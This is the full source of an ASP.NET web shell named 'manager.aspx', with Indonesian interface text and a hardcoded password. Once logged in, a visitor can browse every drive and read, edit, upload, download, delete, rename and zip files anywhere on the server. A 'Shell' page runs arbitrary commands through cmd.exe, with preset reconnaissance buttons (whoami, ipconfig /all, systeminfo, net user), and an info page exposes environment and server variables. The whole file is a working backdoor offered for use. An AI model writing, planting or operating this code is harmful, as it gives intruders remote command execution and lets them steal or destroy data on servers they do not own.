<%@ Page Language="C#" ValidateRequest="false" EnableViewState="false" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Web" %>
<%@ Import Namespace="System.Collections.Generic" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server" language="C#">
    const string PASS = "heker";

    static readonly string[] TEXTS = new string[] {
        ".txt", ".log", ".ini", ".conf", ".config", ".json", ".xml", ".html", ".htm",
        ".css", ".js", ".cs", ".aspx", ".asp", ".php", ".sql", ".md", ".bat", ".cmd",
        ".ps1", ".py", ".sh", ".c", ".h", ".cpp", ".java", ".rb", ".pl", ".yml", ".yaml"
    };

    string H(string s) { return s == null ? "" : HttpUtility.HtmlEncode(s); }
    string U(string s) { return HttpUtility.UrlEncode(s); }
    string Q(string k) { string v = Request.QueryString[k]; return v == null ? "" : v; }
    string Fm(string k) { string v = Request.Form[k]; return v == null ? "" : v; }
    string V(string k) { string v = Fm(k); return v != "" ? v : Q(k); }

    string Cur()
    {
        string p = Q("p");
        if (p == "") p = Fm("p");
        if (p == "") p = Server.MapPath("~/");
        try { return Path.GetFullPath(p); }
        catch { return Server.MapPath("~/"); }
    }

    string Join(string dir, string name)
    {
        if (name == null) name = "";
        try { return Path.IsPathRooted(name) ? Path.GetFullPath(name) : Path.GetFullPath(Path.Combine(dir, name)); }
        catch { return Path.Combine(dir, name); }
    }

    string FS(long b)
    {
        double d = (double)b;
        string[] u = new string[] { "B", "KB", "MB", "GB", "TB" };
        int i = 0;
        while (d >= 1024 && i < 4) { d = d / 1024; i++; }
        return i == 0 ? b.ToString() + u[i] : d.ToString("0.0") + u[i];
    }

    string Attr(FileSystemInfo fi)
    {
        FileAttributes a;
        try { a = fi.Attributes; } catch { return "-"; }
        string s = "";
        if ((a & FileAttributes.ReadOnly) != 0) s += "R";
        if ((a & FileAttributes.Hidden) != 0) s += "H";
        if ((a & FileAttributes.System) != 0) s += "S";
        if ((a & FileAttributes.Archive) != 0) s += "A";
        return s == "" ? "-" : s;
    }

    bool IsText(string name)
    {
        return Array.IndexOf(TEXTS, Path.GetExtension(name).ToLowerInvariant()) >= 0;
    }

    bool Authed() { return Session["mgr"] != null && (bool)Session["mgr"]; }

    void Red(string p, string m)
    {
        Response.Redirect(Request.Path + "?p=" + U(p) + "&m=" + U(m));
    }

    string Css()
    {
        return @"
*{box-sizing:border-box}
body{margin:0;background:#0d1117;color:#c9d1d9;font:13px/1.5 'Segoe UI',Tahoma,Arial,sans-serif}
a{color:#58a6ff;text-decoration:none}a:hover{text-decoration:underline}
.bar{display:flex;gap:6px;flex-wrap:wrap;align-items:center;padding:8px 12px;background:#161b22;border-bottom:1px solid #30363d}
.btn{display:inline-block;padding:5px 10px;background:#21262d;border:1px solid #30363d;border-radius:6px;color:#c9d1d9;cursor:pointer;font-size:12px;line-height:1.4}
.btn:hover{background:#30363d;text-decoration:none}
.green{background:#238636;border-color:#2ea043;color:#fff}.green:hover{background:#2ea043}
.red{background:#8b2c2c;border-color:#b33;color:#fff}
.inline{display:flex;gap:4px;align-items:center;margin:0}
input[type=text],input[type=password],textarea,select{background:#0d1117;border:1px solid #30363d;color:#c9d1d9;border-radius:6px;padding:5px 8px;font:12px Consolas,monospace}
.wide{flex:1;min-width:220px}
.w120{width:130px}
table{width:100%;border-collapse:collapse}
th,td{padding:5px 10px;border-bottom:1px solid #21262d;text-align:left;vertical-align:top}
th{background:#161b22;color:#8b949e;font-weight:600}
tr:hover td{background:#161b22}
.dim{color:#8b949e;font-size:12px}
.crumb{padding:6px 12px;background:#0d1117;border-bottom:1px solid #21262d;word-break:break-all}
.out{background:#010409;border:1px solid #30363d;border-radius:6px;margin:10px 12px;padding:10px;white-space:pre-wrap;word-break:break-all;max-height:70vh;overflow:auto;font:12px Consolas,monospace}
.ed{display:block;width:calc(100% - 24px);margin:10px 12px;height:60vh;white-space:pre}
.short{height:140px}
.msg{margin:10px 12px;padding:8px 10px;background:rgba(31,111,235,.13);border:1px solid rgba(31,111,235,.35);border-radius:6px}
.err{background:rgba(248,81,73,.13);border-color:rgba(248,81,73,.35);color:#ff7b72}
.log{margin:14vh auto;width:320px;padding:20px;background:#161b22;border:1px solid #30363d;border-radius:8px}
.log h1{margin:0 0 12px;font-size:15px;color:#58a6ff}
.log input{width:100%;margin-bottom:8px}
.log .btn{width:100%}
.box{padding:10px 12px;display:flex;gap:8px;flex-wrap:wrap;align-items:center;border-top:1px solid #21262d}
.act a{margin-right:8px}
.code{font:12px Consolas,monospace}
";
    }

    string Crumb(string p)
    {
        StringBuilder sb = new StringBuilder();
        sb.Append("<a href=\"?p=*\">drives</a>");
        if (p != "*" && Path.IsPathRooted(p))
        {
            string root = Path.GetPathRoot(p);
            sb.Append(" / <a href=\"?p=").Append(U(root)).Append("\">").Append(H(root)).Append("</a>");
            string rest = p.Substring(root.Length).TrimEnd('\\', '/');
            if (rest != "")
            {
                string[] parts = rest.Split(new char[] { '\\', '/' });
                string acc = root;
                for (int i = 0; i < parts.Length; i++)
                {
                    if (parts[i] == "") continue;
                    acc = Path.Combine(acc, parts[i]);
                    sb.Append(" / <a href=\"?p=").Append(U(acc)).Append("\">").Append(H(parts[i])).Append("</a>");
                }
            }
        }
        return sb.ToString();
    }

    void Head(string title)
    {
        Response.ContentType = "text/html";
        Response.Write("<!DOCTYPE html><html><head><meta charset=\"utf-8\"><meta name=\"viewport\" content=\"width=device-width,initial-scale=1\"><title>" + H(title) + "</title><style>" + Css() + "</style></head><body>");
    }

    void Foot()
    {
        Response.Write("<scr" + "ipt>function armed(el){if(el.getAttribute('data-a')=='1'){location='?p='+encodeURIComponent(el.getAttribute('data-p'))+'&a=del&f='+encodeURIComponent(el.getAttribute('data-n'))+'&d='+el.getAttribute('data-d');return;}el.setAttribute('data-a','1');el.textContent='Yakin?';setTimeout(function(){el.setAttribute('data-a','0');el.textContent='Del';},4000);}function setCmd(t){var e=document.getElementById('cmd');if(e){e.value=t;e.focus();}}</scr" + "ipt></body></html>");
    }

    void Bar(string p)
    {
        Response.Write("<div class=\"bar\">");
        Response.Write("<a class=\"btn\" href=\"?p=*\">Drives</a>");
        Response.Write("<a class=\"btn\" href=\"?p=" + U(p) + "&a=info\">Info</a>");
        Response.Write("<a class=\"btn\" href=\"?p=" + U(p) + "&a=cmd\">Shell</a>");
        Response.Write("<a class=\"btn\" href=\"?logout=1\">Logout</a>");
        Response.Write("<form method=\"get\" class=\"inline\"><input type=\"text\" name=\"p\" value=\"" + H(p) + "\" class=\"wide\"><button class=\"btn\">Go</button></form>");
        Response.Write("</div>");
        Response.Write("<div class=\"crumb\">" + Crumb(p) + "</div>");
    }

    void RenderLogin(string err)
    {
        Response.ContentType = "text/html";
        Response.Write("<!DOCTYPE html><html><head><meta charset=\"utf-8\"><meta name=\"viewport\" content=\"width=device-width,initial-scale=1\"><title>login</title><style>" + Css() + "</style></head><body>");
        Response.Write("<form class=\"log\" method=\"post\"><h1>manager.aspx</h1><input type=\"password\" name=\"pw\" placeholder=\"password\" autofocus><button class=\"btn green\" name=\"go\" value=\"1\">masuk</button>");
        if (err != "") Response.Write("<div class=\"msg err\">" + H(err) + "</div>");
        Response.Write("</form></body></html>");
    }

    void RenderDrives()
    {
        Response.Write("<table><tr><th>Drive</th><th>Type</th><th>Label</th><th>Total</th><th>Free</th></tr>");
        try
        {
            DriveInfo[] ds = DriveInfo.GetDrives();
            for (int i = 0; i < ds.Length; i++)
            {
                DriveInfo d = ds[i];
                string size = "-", free = "-", label = "-";
                try
                {
                    if (d.IsReady) { size = FS(d.TotalSize); free = FS(d.AvailableFreeSpace); label = d.VolumeLabel; }
                }
                catch { }
                Response.Write("<tr><td><a href=\"?p=" + U(d.Name) + "\">" + H(d.Name) + "</a></td><td>" + H(d.DriveType.ToString()) + "</td><td>" + H(label) + "</td><td>" + size + "</td><td>" + free + "</td></tr>");
            }
        }
        catch (Exception ex) { Response.Write("<tr><td colspan=\"5\" class=\"err\">" + H(ex.Message) + "</td></tr>"); }
        Response.Write("</table>");
    }

    void RenderList(string p)
    {
        Head("fm " + p);
        Bar(p);
        string m = Q("m");
        if (m != "") Response.Write("<div class=\"msg\">" + H(m) + "</div>");
        if (p == "*") { RenderDrives(); Foot(); return; }

        List<DirectoryInfo> dirs = new List<DirectoryInfo>();
        List<FileInfo> files = new List<FileInfo>();
        try
        {
            DirectoryInfo di = new DirectoryInfo(p);
            DirectoryInfo[] dd = di.GetDirectories();
            for (int i = 0; i < dd.Length; i++) dirs.Add(dd[i]);
            FileInfo[] ff = di.GetFiles();
            for (int i = 0; i < ff.Length; i++) files.Add(ff[i]);
        }
        catch (Exception ex) { Response.Write("<div class=\"msg err\">" + H(ex.Message) + "</div>"); }

        dirs.Sort(delegate(DirectoryInfo x, DirectoryInfo y) { return string.Compare(x.Name, y.Name, true); });
        files.Sort(delegate(FileInfo x, FileInfo y) { return string.Compare(x.Name, y.Name, true); });

        Response.Write("<table><tr><th>Name</th><th>Size</th><th>A</th><th>Modified</th><th>Act</th></tr>");
        try
        {
            DirectoryInfo up = new DirectoryInfo(p).Parent;
            if (up != null) Response.Write("<tr><td colspan=\"5\"><a href=\"?p=" + U(up.FullName) + "\">..</a></td></tr>");
        }
        catch { }

        for (int i = 0; i < dirs.Count; i++)
        {
            DirectoryInfo d = dirs[i];
            string n = d.Name;
            Response.Write("<tr><td><a href=\"?p=" + U(d.FullName) + "\">" + H(n) + "/</a></td><td class=\"dim\">-</td><td class=\"dim\">" + Attr(d) + "</td><td class=\"dim\">" + d.LastWriteTime.ToString("yyyy-MM-dd HH:mm") + "</td><td class=\"act\">");
            Response.Write("<a href=\"javascript:void(0)\" class=\"del\" onclick=\"armed(this)\" data-p=\"" + H(p) + "\" data-n=\"" + H(n) + "\" data-d=\"1\">Del</a>");
            Response.Write("<a href=\"?p=" + U(p) + "&a=renform&f=" + U(n) + "\">Ren</a>");
            Response.Write("<a href=\"?p=" + U(p) + "&a=zip&f=" + U(n) + "\">Zip</a>");
            Response.Write("</td></tr>");
        }
        for (int i = 0; i < files.Count; i++)
        {
            FileInfo f = files[i];
            string n = f.Name;
            string baseUrl = "?p=" + U(p) + "&f=" + U(n);
            Response.Write("<tr><td><a href=\"" + baseUrl + "&a=view\">" + H(n) + "</a></td><td class=\"dim\">" + FS(f.Length) + "</td><td class=\"dim\">" + Attr(f) + "</td><td class=\"dim\">" + f.LastWriteTime.ToString("yyyy-MM-dd HH:mm") + "</td><td class=\"act\">");
            Response.Write("<a href=\"" + baseUrl + "&a=edit\">Edit</a>");
            Response.Write("<a href=\"" + baseUrl + "&a=dl\">DL</a>");
            Response.Write("<a href=\"?p=" + U(p) + "&a=renform&f=" + U(n) + "\">Ren</a>");
            if (Path.GetExtension(n).ToLowerInvariant() == ".zip")
                Response.Write("<a href=\"" + baseUrl + "&a=unzip\">Unzip</a>");
            Response.Write("<a href=\"javascript:void(0)\" class=\"del\" onclick=\"armed(this)\" data-p=\"" + H(p) + "\" data-n=\"" + H(n) + "\" data-d=\"0\">Del</a>");
            Response.Write("</td></tr>");
        }
        Response.Write("</table>");

        Response.Write("<div class=\"box\">");
        Response.Write("<form method=\"post\" action=\"?p=" + U(p) + "&a=mkdir\" class=\"inline\"><input type=\"hidden\" name=\"p\" value=\"" + H(p) + "\"><input type=\"text\" name=\"name\" placeholder=\"folder baru\" class=\"w120\"><button class=\"btn\">mkdir</button></form>");
        Response.Write("<form method=\"post\" action=\"?p=" + U(p) + "&a=mkfile\" class=\"inline\"><input type=\"hidden\" name=\"p\" value=\"" + H(p) + "\"><input type=\"text\" name=\"name\" placeholder=\"file baru\" class=\"w120\"><button class=\"btn\">mkfile</button></form>");
        Response.Write("<form method=\"post\" enctype=\"multipart/form-data\" action=\"?p=" + U(p) + "&a=up\" class=\"inline\"><input type=\"hidden\" name=\"p\" value=\"" + H(p) + "\"><input type=\"file\" name=\"up\" multiple><button class=\"btn green\">upload</button></form>");
        Response.Write("</div>");
        Foot();
    }

    string ReadText(string f, int max)
    {
        FileInfo fi = new FileInfo(f);
        int len = (int)Math.Min((long)max, fi.Length);
        if (len <= 0) return "";
        byte[] buf = new byte[len];
        int got = 0;
        using (FileStream s = new FileStream(f, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
        {
            got = s.Read(buf, 0, len);
        }
        for (int i = 0; i < Math.Min(got, 8192); i++)
            if (buf[i] == 0) return "[binary file - pakai Download]";
        return Encoding.UTF8.GetString(buf, 0, got);
    }

    void RenderView(string p)
    {
        string name = Q("f");
        string f = Join(p, name);
        Head("view " + name);
        Bar(p);
        Response.Write("<div class=\"bar\"><a class=\"btn\" href=\"?p=" + U(p) + "&f=" + U(name) + "&a=edit\">Edit</a><a class=\"btn\" href=\"?p=" + U(p) + "&f=" + U(name) + "&a=dl\">Download</a><a class=\"btn\" href=\"?p=" + U(p) + "\">Back</a><span class=\"dim\">" + H(f) + "</span></div>");
        try
        {
            FileInfo fi = new FileInfo(f);
            if (!fi.Exists) Response.Write("<div class=\"msg err\">file not found</div>");
            else
            {
                Response.Write("<div class=\"crumb dim\">" + FS(fi.Length) + " &middot; " + fi.LastWriteTime.ToString("yyyy-MM-dd HH:mm:ss") + "</div>");
                Response.Write("<pre class=\"out\">" + H(ReadText(f, 2097152)) + "</pre>");
            }
        }
        catch (Exception ex) { Response.Write("<div class=\"msg err\">" + H(ex.Message) + "</div>"); }
        Foot();
    }

    void RenderEdit(string p)
    {
        string name = Q("f");
        string f = Join(p, name);
        string c = "";
        try { if (File.Exists(f)) c = ReadText(f, 4194304); }
        catch (Exception ex) { Response.Write("<div class=\"msg err\">" + H(ex.Message) + "</div>"); }
        Head("edit " + name);
        Bar(p);
        Response.Write("<form method=\"post\" action=\"?p=" + U(p) + "&a=save\">");
        Response.Write("<input type=\"hidden\" name=\"p\" value=\"" + H(p) + "\"><input type=\"hidden\" name=\"f\" value=\"" + H(name) + "\">");
        Response.Write("<div class=\"bar\"><span class=\"dim\">" + H(f) + "</span><button class=\"btn green\">Save</button><a class=\"btn\" href=\"?p=" + U(p) + "\">Back</a></div>");
        Response.Write("<textarea name=\"c\" class=\"ed\" spellcheck=\"false\">" + H(c) + "</textarea></form>");
        Foot();
    }

    void RenderRen(string p)
    {
        string name = Q("f");
        Head("rename " + name);
        Bar(p);
        Response.Write("<form method=\"post\" action=\"?p=" + U(p) + "&a=ren\">");
        Response.Write("<input type=\"hidden\" name=\"p\" value=\"" + H(p) + "\"><input type=\"hidden\" name=\"f\" value=\"" + H(name) + "\">");
        Response.Write("<div class=\"msg\">rename <b>" + H(name) + "</b> &rarr;</div>");
        Response.Write("<div class=\"box\"><input type=\"text\" name=\"to\" value=\"" + H(name) + "\" class=\"wide\"><button class=\"btn green\">Rename</button></div></form>");
        Foot();
    }

    void RenderShell(string p)
    {
        Head("shell");
        Bar(p);
        string cmd = Fm("cmd");
        Response.Write("<form method=\"post\" action=\"?p=" + U(p) + "&a=cmd\">");
        Response.Write("<div class=\"bar\"><span class=\"dim\">cwd: " + H(p) + "</span><button class=\"btn green\">Run</button>");
        Response.Write("<a class=\"btn\" href=\"javascript:void(0)\" onclick=\"setCmd('whoami &amp;&amp; hostname')\">whoami</a>");
        Response.Write("<a class=\"btn\" href=\"javascript:void(0)\" onclick=\"setCmd('dir')\">dir</a>");
        Response.Write("<a class=\"btn\" href=\"javascript:void(0)\" onclick=\"setCmd('ipconfig /all')\">ipconfig</a>");
        Response.Write("<a class=\"btn\" href=\"javascript:void(0)\" onclick=\"setCmd('systeminfo')\">systeminfo</a>");
        Response.Write("<a class=\"btn\" href=\"javascript:void(0)\" onclick=\"setCmd('net user')\">net user</a>");
        Response.Write("</div>");
        Response.Write("<textarea id=\"cmd\" name=\"cmd\" class=\"ed short\" spellcheck=\"false\">" + H(cmd) + "</textarea>");
        Response.Write("<input type=\"hidden\" name=\"p\" value=\"" + H(p) + "\"></form>");
        if (cmd != "") Response.Write("<pre class=\"out\">" + H(RunCmd(p, cmd)) + "</pre>");
        Foot();
    }

    string RunCmd(string cwd, string cmd)
    {
        try
        {
            ProcessStartInfo si = new ProcessStartInfo();
            string com = Environment.GetEnvironmentVariable("ComSpec");
            si.FileName = (com == null || com == "") ? "cmd.exe" : com;
            si.Arguments = "/c " + cmd;
            si.WorkingDirectory = cwd;
            si.UseShellExecute = false;
            si.RedirectStandardOutput = true;
            si.RedirectStandardError = true;
            si.CreateNoWindow = true;
            Process pr = Process.Start(si);
            string so = pr.StandardOutput.ReadToEnd();
            string se = pr.StandardError.ReadToEnd();
            if (!pr.WaitForExit(60000)) { try { pr.Kill(); } catch { } return so + "\n[timeout 60s, killed]"; }
            return so + (se == "" ? "" : "\n[stderr]\n" + se) + "\n[exit=" + pr.ExitCode + "]";
        }
        catch (Exception ex) { return "exec failed: " + ex.Message; }
    }

    void Row(string k, string v)
    {
        Response.Write("<tr><th style=\"width:220px\">" + H(k) + "</th><td class=\"code\">" + H(v) + "</td></tr>");
    }

    void RenderInfo(string p)
    {
        Head("info");
        Bar(p);
        Response.Write("<table>");
        Row("OS", Environment.OSVersion.ToString());
        Row("64-bit process", IntPtr.Size == 8 ? "yes" : "no");
        Row("Machine", Environment.MachineName);
        Row("User", Environment.UserName);
        Row("UserDomain", Environment.UserDomainName);
        Row("CLR", Environment.Version.ToString());
        Row("ProcessorCount", Environment.ProcessorCount.ToString());
        Row("CurrentDirectory", Directory.GetCurrentDirectory());
        Row("AppPath", Server.MapPath("~/"));
        Row("ScriptPath", Request.PhysicalPath);
        Row("SystemDir", Environment.SystemDirectory);
        Row("Temp", Path.GetTempPath());
        Row("PATH", Environment.GetEnvironmentVariable("PATH"));
        Response.Write("</table>");

        Response.Write("<div class=\"crumb dim\">Logical drives</div>");
        RenderDrives();

        Response.Write("<div class=\"crumb dim\">Server variables</div><table>");
        try
        {
            System.Collections.Specialized.NameValueCollection sv = Request.ServerVariables;
            for (int i = 0; i < sv.Count; i++) Row(sv.GetKey(i), sv.Get(i));
        }
        catch { }
        Response.Write("</table>");
        Foot();
    }

    void DoDl(string p)
    {
        string f = Join(p, Q("f"));
        if (!File.Exists(f)) { Red(p, "file not found: " + Q("f")); return; }
        FileInfo fi = new FileInfo(f);
        Response.Clear();
        Response.ContentType = "application/octet-stream";
        Response.AddHeader("Content-Disposition", "attachment; filename=\"" + fi.Name.Replace("\"", "") + "\"");
        Response.AddHeader("Content-Length", fi.Length.ToString());
        Response.TransmitFile(f);
        Response.End();
    }

    void DoSave(string p)
    {
        string f = Join(p, Fm("f"));
        string c = Fm("c");
        try
        {
            File.WriteAllText(f, c, new UTF8Encoding(false));
            Red(p, "saved " + Path.GetFileName(f) + " (" + c.Length + " chars)");
        }
        catch (Exception ex) { Red(p, "save failed: " + ex.Message); }
    }

    void DoUp(string p)
    {
        int n = 0;
        StringBuilder err = new StringBuilder();
        for (int i = 0; i < Request.Files.Count; i++)
        {
            HttpPostedFile f = Request.Files[i];
            if (f == null || f.ContentLength <= 0) continue;
            try
            {
                string dest = Path.Combine(p, Path.GetFileName(f.FileName));
                f.SaveAs(dest);
                n++;
            }
            catch (Exception ex) { err.Append(ex.Message).Append("; "); }
        }
        Red(p, "uploaded " + n + " file(s)" + (err.Length > 0 ? " | error: " + err.ToString() : ""));
    }

    void DoMkdir(string p)
    {
        string name = Fm("name");
        if (name == "") { Red(p, "nama folder kosong"); return; }
        try { Directory.CreateDirectory(Join(p, name)); Red(p, "folder dibuat: " + name); }
        catch (Exception ex) { Red(p, "mkdir failed: " + ex.Message); }
    }

    void DoMkfile(string p)
    {
        string name = Fm("name");
        if (name == "") { Red(p, "nama file kosong"); return; }
        string f = Join(p, name);
        try
        {
            if (File.Exists(f)) { Red(p, "sudah ada: " + name); return; }
            File.WriteAllText(f, "", new UTF8Encoding(false));
            Red(p, "file dibuat: " + name);
        }
        catch (Exception ex) { Red(p, "mkfile failed: " + ex.Message); }
    }

    void DoRen(string p)
    {
        string f = Join(p, Fm("f"));
        string to = Fm("to");
        if (to == "") { Red(p, "nama baru kosong"); return; }
        string dst = Join(p, to);
        try
        {
            if (Directory.Exists(f)) Directory.Move(f, dst);
            else if (File.Exists(f)) File.Move(f, dst);
            else { Red(p, "not found: " + Fm("f")); return; }
            Red(p, "renamed -> " + to);
        }
        catch (Exception ex) { Red(p, "rename failed: " + ex.Message); }
    }

    void DoDel(string p)
    {
        string f = Join(p, V("f"));
        try
        {
            if (Directory.Exists(f)) Directory.Delete(f, true);
            else if (File.Exists(f)) File.Delete(f);
            else { Red(p, "not found: " + V("f")); return; }
            Red(p, "deleted: " + V("f"));
        }
        catch (Exception ex) { Red(p, "delete failed: " + ex.Message); }
    }

    string InnerEx(Exception ex)
    {
        while (ex.InnerException != null) ex = ex.InnerException;
        return ex.Message;
    }

    void DoZip(string p)
    {
        string name = V("f");
        string src = Join(p, name);
        string dstName = V("dest");
        if (dstName == "") dstName = name.TrimEnd('\\', '/') + ".zip";
        string dst = Join(p, dstName);
        try
        {
            Type t = Type.GetType("System.IO.Compression.ZipFile, System.IO.Compression.FileSystem");
            if (t == null) { Red(p, "ZipFile tidak tersedia (butuh .NET 4.5+)"); return; }
            t.GetMethod("CreateFromDirectory", new Type[] { typeof(string), typeof(string) }).Invoke(null, new object[] { src, dst });
            Red(p, "zipped -> " + dstName + " (" + FS(new FileInfo(dst).Length) + ")");
        }
        catch (Exception ex) { Red(p, "zip failed: " + InnerEx(ex)); }
    }

    void DoUnzip(string p)
    {
        string name = V("f");
        string src = Join(p, name);
        string dstName = V("dest");
        if (dstName == "") dstName = Path.GetFileNameWithoutExtension(name);
        string dst = Join(p, dstName);
        try
        {
            Type t = Type.GetType("System.IO.Compression.ZipFile, System.IO.Compression.FileSystem");
            if (t == null) { Red(p, "ZipFile tidak tersedia (butuh .NET 4.5+)"); return; }
            Directory.CreateDirectory(dst);
            t.GetMethod("ExtractToDirectory", new Type[] { typeof(string), typeof(string) }).Invoke(null, new object[] { src, dst });
            Red(p, "unzipped -> " + dstName);
        }
        catch (Exception ex) { Red(p, "unzip failed: " + InnerEx(ex)); }
    }

    protected void Page_Load(object sender, EventArgs e)
    {
        Response.ContentEncoding = Encoding.UTF8;
        Response.Charset = "utf-8";
        Response.Cache.SetCacheability(HttpCacheability.NoCache);

        if (Q("logout") == "1") { Session.Clear(); Response.Redirect(Request.Path); return; }

        if (!Authed())
        {
            if (Request.HttpMethod == "POST" && Fm("pw") != "")
            {
                if (Fm("pw") == PASS)
                {
                    Session["mgr"] = true;
                    Response.Redirect(Request.Path + "?p=" + U(Server.MapPath("~/")));
                    return;
                }
                RenderLogin("wrong password");
                return;
            }
            RenderLogin("");
            return;
        }

        string p = Cur();
        string a = Q("a");
        if (a == "") a = Fm("a");
        switch (a)
        {
            case "dl": DoDl(p); return;
            case "view": RenderView(p); return;
            case "edit": RenderEdit(p); return;
            case "save": DoSave(p); return;
            case "up": DoUp(p); return;
            case "mkdir": DoMkdir(p); return;
            case "mkfile": DoMkfile(p); return;
            case "renform": RenderRen(p); return;
            case "ren": DoRen(p); return;
            case "del": DoDel(p); return;
            case "zip": DoZip(p); return;
            case "unzip": DoUnzip(p); return;
            case "cmd": RenderShell(p); return;
            case "info": RenderInfo(p); return;
            default: RenderList(p); return;
        }
    }
</script>
